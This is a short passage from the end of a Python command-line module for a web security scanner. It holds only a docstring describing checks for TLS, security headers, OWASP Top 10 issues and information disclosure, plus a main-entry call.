    Web Security Scanner - Comprehensive security scanning CLI tool

    A modern Python CLI for scanning websites for common security vulnerabilities
    including SSL/TLS issues, security headers, OWASP Top 10, and information disclosure.
    """
    pass


if __name__ == '__main__':
    app()
